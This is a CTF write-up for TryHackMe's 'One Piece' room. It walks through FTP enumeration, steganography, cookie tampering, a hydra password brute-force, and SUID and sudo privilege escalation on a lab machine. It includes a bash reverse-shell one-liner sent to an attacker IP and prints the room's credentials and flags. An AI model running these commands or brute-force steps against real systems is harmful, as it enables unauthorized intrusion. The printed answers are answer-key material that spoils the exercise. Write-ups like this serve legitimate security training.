# One Piece CTF — Writeup

My hands-on writeup for TryHackMe's **One Piece** room — a puzzle-driven CTF themed around the One Piece manga/anime.

**Spoiler warning:** this room (and this writeup) spoils the full room, up through getting root.

## Room Info

- **Time:** ~75 min (took me longer — plenty of rabbit holes)
- **Format:** puzzle-style CTF — "required skills are pretty basic, but solving the enigmas to know what you need to do may be trickier." Pirates set rabbit holes on purpose.
- **Goal:** find the One Piece and become the Pirate King.
- **Services:** FTP (21, anonymous), SSH (22), HTTP (80)

## 1. Recon

Standard nmap sweep confirmed the three open services and that HTTP was serving a custom "New World" themed site.

```bash
nmap -sC -sV -p- <target>
```

## 2. FTP — anonymous login, hidden directory

Anonymous FTP login worked, but a plain `curl` listing didn't show everything — the room hides a directory as a dotfile, which `curl`'s default listing silently drops. Switching to Python's `ftplib` with an explicit `LIST -a` revealed it:

```python
from ftplib import FTP
ftp = FTP('<target>')
ftp.login()
ftp.retrlines('LIST -a')
```

That surfaced `.the_whale_tree/`, containing `.secret_room.txt` (flavor text) and `.road_poneglyph.jpeg`.

## 3. 1st Road Poneglyph — steghide, blank passphrase

```bash
steghide extract -sf .road_poneglyph.jpeg
```

Worked on the first try with a **blank passphrase** and dropped a Base32-encoded text file — the 1st Road Poneglyph fragment.

## 4. Web enumeration — Dressrosa, CSS → JPEG comment → strings chain

The web root led to `/dr3ssr0s4.html` (Dressrosa). The page's own CSS (`dressrosa_style.css`) pointed at an image **relative to web root**, not `/images/` like I first assumed:

```css
background-image: url("../king_kong_gun.jpg");
```

That image's **JPEG comment** (via `exiftool`) read "Doflamingo is `/ko.jpg`". Fetching that file and running `strings` on it revealed the next path:

> "Congratulations, this is the Log Pose that should lead you to the next island: `/wh0l3_c4k3.php`"

Neither image had real steganographic data — the path was just sitting in plain metadata/strings, classic CTF misdirection.

## 5. Cookie manipulation — Whole Cake, 2nd Poneglyph

`/wh0l3_c4k3.php` set a cookie named `cookie` with value `NoCakeForYou`. Flipping it to `CakeForYou` and POSTing unlocked the 2nd Poneglyph and a pointer to `/r4nd0m.html` (Buggy the Clown).

```bash
sed -i 's/NoCakeForYou/CakeForYou/' cookies.txt
curl -s -b cookies.txt -X POST <url> -o wholecake_response.html
grep -oP '(?<=Road Poneglyph: )[A-Z2-7]+' wholecake_response.html > poneglyph2.txt
```

(Large Base32 blobs kept getting silently truncated when pasted by hand — switching to having the server/grep extract the string directly into a file fixed that for every fragment from here on.)

## 6. Buggy the Clown — mini-games, JS source shortcut

`/r4nd0m.html` linked two mini-games (`brick_breaker.html`, `brain_teaser.html`). Rather than actually solving the cube-rotation puzzle, the client-side JS gave the next path away directly:

```js
document.getElementById('back').textContent = "Log Pose: /0n1g4sh1m4.php"
```

## 7. Onigashima — steghide with a known passphrase, hydra brute-force

`/0n1g4sh1m4.php` had a login form and a file-upload form, and referenced `kaido.jpeg`. Steghide with passphrase `imabeast` extracted the username:

```bash
steghide extract -sf kaido.jpeg -p imabeast
cat kaido_login.txt
# Username:K1ng_0f_th3_B3@sts
```

The page's own hint — *"Speaking about brute force, Kaido is unbeatable"* — was the nudge to brute-force the login form itself:

```bash
hydra -l 'K1ng_0f_th3_B3@sts' -P /usr/share/wordlists/rockyou.txt <target> \
  http-post-form "/0n1g4sh1m4.php:user=^USER^&password=^PASS^&submit_creds=Login:F=ERROR" -t 32
```

Found `thebeast` — logging in with that returned the **3rd Road Poneglyph**.

**Rabbit hole confirmed:** the file-upload form on this page looked like a path to RCE, but every upload (`.php`, `.phtml`, `.php5`, authenticated or not) returned a byte-identical generic response, and no uploaded file was ever reachable at any guessed path. It's a decoy — matching the room's own warning text and the literally-named `rabbit_hole.png` (confirmed empty via `zsteg`).

## 8. 4th Road Poneglyph — the "unspecified" wordplay

After collecting 3, the room says:

> *"...the location of this last Poneglyph is **unspecified**."*

That's not a hint that the location is unknown — it's the literal path:

```bash
curl -s http://<target>/unspecified -o unspecified.html
```

That returned the 4th and final Poneglyph fragment.

## 9. Combining all 4 — the real decode chain

Each fragment on its own looked like noise once decoded — the trick is to **concatenate all four raw Base32 strings first**, then run the whole chain once:

```
Base32 → Morse code (digit-mapped) → Binary → Hex → Base58 → Base64
```

```python
import base64, base58

morse_digit = {
    '-----':'0','.----':'1','..---':'2','...--':'3','....-':'4',
    '.....':'5','-....':'6','--...':'7','---..':'8','----.':'9'
}

raw = open('combined_b32.txt').read().strip()          # ponegliph1+2+3+4 concatenated
decoded = base64.b32decode(raw).decode()

bits = ''
for line in decoded.strip().split('\n'):
    for token in line.split():
        bits += morse_digit[token]

hex_ascii = bytearray(int(bits[i:i+8], 2) for i in range(0, len(bits), 8))
raw_bytes = bytes.fromhex(hex_ascii.decode())
b58 = base58.b58decode(raw_bytes)
final = base64.b64decode(b58)
print(final.decode())
```

Output:

```
M0nk3y_D_7uffy:1_w1ll_b3_th3_p1r@t3_k1ng!
```

That's `username:password` — straight to SSH.

## 10. SSH + privilege escalation

```bash
ssh M0nk3y_D_7uffy@<target>
# password: 1_w1ll_b3_th3_p1r@t3_k1ng!
```

`find / -perm -4000` turned up a custom SUID binary:

```
-rwsr-xr-x 1 7uffy_vs_T3@ch teach /usr/bin/gomugomunooo_king_kobraaa
```

Running it drops into an interactive Python 3.6 REPL with an **effective** UID of `7uffy_vs_T3@ch` — but spawning a shell with `os.system()` silently drops that privilege (it wraps the command in an extra `/bin/sh -c`, which resets it before your inner shell even starts). The fix is to exec directly, no wrapping shell:

```bash
/usr/bin/gomugomunooo_king_kobraaa -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

That gives a real shell as `7uffy_vs_T3@ch`. Their home directory had a `.password.txt`:

```
7uffy_vs_T3@ch:Wh0_w1ll_b3_th3_k1ng?
```

`su`-ing properly with that password (not just the SUID effective-UID trick) makes it your *real* UID too, which matters because `sudo` checks the real UID:

```bash
su 7uffy_vs_T3@ch
sudo -l
# (ALL) /usr/local/bin/less
```

`/usr/local/bin/less` turned out to be a root-owned, **append-only** script (`chattr +a`) — can't overwrite it, but can append to it:

```bash
echo '/bin/bash -i >& /dev/tcp/<attacker-ip>/4444 0>&1' >> /usr/local/bin/less
```

With a listener running (`nc -lvnp 4444`), triggering it via `sudo` executes the appended line as root:

```bash
sudo /usr/local/bin/less
```

## 11. Root — the One Piece

```bash
cat /usr/share/mysterious/on3_p1ec3.txt
# One Piece: S3cr3ts_0f_tH3_W0rlD_&_0f_Th3_P@st$
```

## Answers

| Question | Answer |
|---|---|
| 2nd Emperor met navigating the Apache Sea | Kaido of the Beasts |
| Hidden message of the 4 Road Poneglyphs | `M0nk3y_D_7uffy:1_w1ll_b3_th3_p1r@t3_k1ng!` |
| Who's on Laugh Tale at the same time as Luffy | Marshall D Teach |
| What allowed Luffy to win the fight | Willpower |
| The One Piece | `S3cr3ts_0f_tH3_W0rlD_&_0f_Th3_P@st$` |

## Lessons / Takeaways

- Don't trust generic walkthrough phrasing for file paths blindly — always check the page's own CSS/JS/comments for the *actual* relative path (the `/images/` vs web-root mixup cost time).
- A room's own narrative text is often a literal instruction, not flavor — "the location is unspecified" *was* the path; "Kaido is unbeatable" *was* the brute-force hint.
- Decoy/rabbit-hole content is deliberate here (the room says so outright) — spend a fixed, bounded amount of time ruling something out (identical responses, empty zsteg results) rather than chasing it indefinitely.
- `os.system()` in a Python SUID binary isn't equivalent to `os.execl()` — it wraps your command in an extra shell that can silently drop elevated privileges before your real payload runs.
- `sudo` cares about your **real** UID, not just effective UID — `su` properly (with the right password) rather than relying on a SUID shortcut alone.
- Append-only (`chattr +a`) files that are still world-writable are a privesc primitive: you can't overwrite, but you can extend a script that something privileged will run later.

## Tools used

`nmap`, `curl`, Python `ftplib`, `steghide`, `exiftool`, `strings`, `zsteg`, `hydra`, custom Python (Base32/Morse/Hex/Base58/Base64 decode chain), `ssh`, `sshpass`, `nc`/`rlwrap`, `chattr`/`lsattr` concepts, basic bash scripting throughout.
